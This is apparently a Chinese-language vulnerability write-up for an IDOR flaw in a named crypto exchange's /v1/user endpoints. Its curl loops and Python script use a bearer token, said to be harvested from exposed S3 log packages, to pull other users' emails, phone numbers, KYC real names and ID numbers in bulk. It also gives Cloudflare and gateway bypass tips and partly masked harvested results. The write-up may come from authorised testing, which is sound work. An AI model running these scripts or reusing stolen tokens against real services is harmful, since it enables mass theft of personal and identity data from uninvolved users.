# BitradeX app.bitradex.ai /v1/user/* 水平越权（IDOR）

## 1. 结论
`GET /v1/user/detail?id=<uid>` 与 `GET /v1/user/auth?id=<uid>` 只做「是否登录」校验，
不做「该 id 是否属于当前登录用户」的归属校验。任一普通用户 accessToken 可读任意 UID 的
邮箱、手机号、国家码、推荐人、注册时间，以及 KYC 真实姓名与证件号。

- 入口：https://app.bitradex.ai/v1/user/detail?id=<uid>
        https://app.bitradex.ai/v1/user/auth?id=<uid>
        批量：/v1/user/getUserInfoByIds/<uid1>,<uid2>
- 鉴权模型：仅有 Authorization: Bearer <JWT>（任意普通用户），无角色要求
- UID 形态：11 位连续数字（如 74380598482 / 71756264022 / 77718463126）
- 接口来源：本任务 finding#252 泄露的 swagger 文档；网关对 /internal、/admin 子串有过滤，
  但 /v1/user/* 未被覆盖

## 2. 前置条件
1) 任一有效普通用户 JWT（本靶标获取路径：匿名可读 S3 桶 static2.bitradex.co
   的 app/user/rpt/*.zip 日志包，grep 'Bearer ' 直接拿到真实用户 token，见 KB #597）
2) 请求带浏览器 User-Agent（否则 Cloudflare 返回 456）
3) 直连 app.bitradex.ai，不要用 www 前置（部分路径 444）
4) 需要若干他人 UID（本靶标可从历史泄露数据/邀请关系接口取得）

## 3. 复现

### 3.0 阴性对照（证明接口需要登录态）
```bash
curl -sk -A 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36' \
  'https://app.bitradex.ai/v1/user/detail?id=74380598482'
# -> 200 {"code":401,"msg":"Token expire."}
```

### 3.1 读他人账号资料
```bash
TOKEN='<REDACTED>'
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36'

curl -sk -A "$UA" -H "Authorization: Bearer $TOKEN" \
  'https://app.bitradex.ai/v1/user/detail?id=74380598482'
# 200 {"id":74380598482,"userName":"d***@gmail.com","email":"d***@gmail.com",
#      "countryId":136,"recommendId":74168547507,"regTime":1774976607}

curl -sk -A "$UA" -H "Authorization: Bearer $TOKEN" \
  'https://app.bitradex.ai/v1/user/detail?id=77718463126'
# 200 {"userName":"t***@gmail.com","mobile":"09011254***","countryCode":"81","regTime":1781495873}
```

### 3.2 读他人 KYC 实名与证件号
```bash
curl -sk -A "$UA" -H "Authorization: Bearer $TOKEN" \
  'https://app.bitradex.ai/v1/user/auth?id=71756264022'
# 200 {"realName":"<REDACTED-PII>","cardId":"<REDACTED-PII>","realAuth":0,
#      "authLevel":1,"userName":"N***@gmail.com"}

curl -sk -A "$UA" -H "Authorization: Bearer $TOKEN" \
  'https://app.bitradex.ai/v1/user/auth?id=79623283352'
# 200 {"realName":"<REDACTED-PII>","cardId":"<REDACTED-PII>","realAuth":2,
#      "authLevel":1,"userName":"h***@gmail.com"}
```

### 3.3 批量
```bash
for uid in 74380598482 77718463126 71756264022 79623283352; do
  echo "== $uid"
  curl -sk -A "$UA" -H "Authorization: Bearer $TOKEN" \
    "https://app.bitradex.ai/v1/user/detail?id=$uid"; echo
  curl -sk -A "$UA" -H "Authorization: Bearer $TOKEN" \
    "https://app.bitradex.ai/v1/user/auth?id=$uid"; echo
  sleep 0.5
done

# 批量接口变体（一次取多人）
curl -sk -A "$UA" -H "Authorization: Bearer $TOKEN" \
  'https://app.bitradex.ai/v1/user/getUserInfoByIds/75049851913,74380598482'
```

### 3.4 python 版
```python
import time, requests

BASE = "https://app.bitradex.ai"
TOKEN = "<REDACTED>"
H = {
    "Authorization": f"Bearer {TOKEN}",
    "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36",
}

def probe(uid):
    out = {}
    for name in ("detail", "auth"):
        r = requests.get(f"{BASE}/v1/user/{name}", params={"id": uid}, headers=H, timeout=15)
        out[name] = (r.status_code, r.text[:400])
        time.sleep(0.3)
    return out

for uid in [74380598482, 77718463126, 71756264022, 79623283352]:
    print(uid, probe(uid))
```

## 4. 判据
- 成立：HTTP 200，且响应里的 id / userName / email / realName 对应**传入的 uid**，
  而该 uid ≠ token 所属用户。
- 不成立：401「Token expire.」= 连登录态都没过（token 问题，不是接口问题）；
  或返回数据始终是自己 → 有归属校验。
- `auth` 接口对未做 KYC 的用户字段为空/`realAuth=0`，属正常，不代表接口不通。

## 5. 实测结果（task#7 / finding#256）
- 10 个真实 UID 批量：detail 返回邮箱 10/10；auth 返回实名+证件号 2/10。
- 2 例完整实名与 13 位证件号，1 例泰国实名、1 例日本实名。
- 无 token 同一请求：200 {"code":401,"msg":"Token expire."}。

## 6. 失败常见原因
1) token 过期（本 token exp 2026-12-04）→ 重新从日志包取。
2) 缺浏览器 UA / 走 www 前置 → Cloudflare 456 / 444。
3) 只测自己的 uid → 假阴性；必须同时测「他人 uid + 不存在 uid」对照。
4) 网关前置过滤 /internal、/admin，但 /v1/user 不在名单，若目标有 WAF 需先确认路径可达。

## 7. 关联条目
- KB #597 公开 S3 桶日志包泄露 accessToken（token 来源）
- KB #608 /v3/api-docs 普通用户可读（接口清单来源）
- KB #607 /v1/invite/* userId 水平越权（同产品同类缺陷）
- KB #591 /v1/user/msg/doSendCode 未授权邮箱枚举（可先筛出有效账号）
